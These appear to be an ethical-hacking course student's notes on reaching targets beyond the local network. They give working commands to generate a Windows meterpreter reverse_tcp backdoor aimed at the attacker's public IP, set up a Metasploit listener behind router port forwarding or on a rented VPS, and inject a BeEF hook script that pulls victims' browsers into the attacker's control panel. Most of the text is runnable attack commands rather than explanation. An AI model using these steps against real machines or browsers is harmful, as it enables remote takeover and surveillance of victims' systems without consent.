# Gaining Access - Hacking Outside The Local Network

## Overview of the Setup

So far everything has been on a local network — attacker and target on the same subnet. In the real world, the target is usually somewhere else on the internet.

The challenge: when my backdoor on the target machine tries to connect back to me (`reverse_tcp`), it needs to reach my public IP. But I'm probably behind a router doing NAT. The incoming connection hits my router's public IP, and the router doesn't know which machine on my local network to forward it to.

The fix: **port forwarding**.

```
Target (anywhere on internet)
         ↓
   My public IP:4444
         ↓ (router forwards port 4444 to my machine)
   My local IP:4444 (Kali)
```

I also need to use my public IP in the LHOST field when generating the backdoor, not my local 192.168.x.x address.

---

## Ex1 - Generating a Backdoor That Works Outside the Network

The key change: `LHOST` must be my **public IP**, not my local network IP.

```bash
# Find my public IP
curl ifconfig.me

# Generate the backdoor with public IP
msfvenom -p windows/x64/meterpreter/reverse_tcp \
         LHOST=<MY_PUBLIC_IP> \
         LPORT=4444 \
         -f exe -o backdoor_external.exe
```

The listener on my Kali machine:

```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 0.0.0.0    # listen on all interfaces
set LPORT 4444
run
```

`0.0.0.0` means listen on all interfaces — Kali will accept the connection on whichever interface it arrives on.

---

## Configuring The Router To Forward Connections To Kali

### What port forwarding does

The router receives all incoming traffic on its public IP. Port forwarding tells it: "when traffic arrives on port 4444, forward it to 192.168.1.100 (Kali) on port 4444."

### How to set it up

1. Log into the router admin panel (`192.168.1.1` or `192.168.0.1`)
2. Find the Port Forwarding section (sometimes under "NAT", "Virtual Server", or "Advanced")
3. Add a new rule:
   - External port: 4444
   - Internal IP: Kali's local IP (check with `ip a`)
   - Internal port: 4444
   - Protocol: TCP
4. Save

### Finding Kali's local IP

```bash
ip a
# Look for the interface connected to the router (usually eth0 or wlan0)
# The IP looks like 192.168.1.x or 10.0.0.x
```

### Testing the port forwarding

From Kali, start the listener. Then from an external machine (or a phone on mobile data), try to reach `MY_PUBLIC_IP:4444`. The connection should reach Kali.

```bash
# From an external machine
nc MY_PUBLIC_IP 4444
```

> If the ISP uses CGNAT (Carrier-Grade NAT), port forwarding may not work — the "public" IP shown on the router isn't actually publicly reachable. This is common with mobile/broadband ISPs. A VPS is the workaround.

### Alternative: use a VPS as the listener

Rent a cheap VPS (DigitalOcean, Vultr, Linode — $5/month). Set the listener there. Use the VPS's public IP in `LHOST`. No port forwarding needed.

```bash
# On the VPS
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 4444
run
```

---

## Ex2 - Using BeEF Outside the Network

Same concept — BeEF's hook script needs to point to a publicly reachable IP.

```bash
# Start BeEF on Kali
sudo beef-xss

# The hook URL in the injected script must use the public IP
<script src="http://MY_PUBLIC_IP:3000/hook.js"></script>
```

Port forward 3000 (BeEF's default port) to Kali on the router, or run BeEF on a VPS.

If using a VPS:
```bash
# On VPS — forward BeEF's ports
# BeEF uses 3000 for the hook
# Install and run BeEF on the VPS directly
```

The victim's browser anywhere in the world loads the hook script, connects to the public IP, and appears in BeEF's control panel.

---

_@kayShahbaaz (kayn0x)_
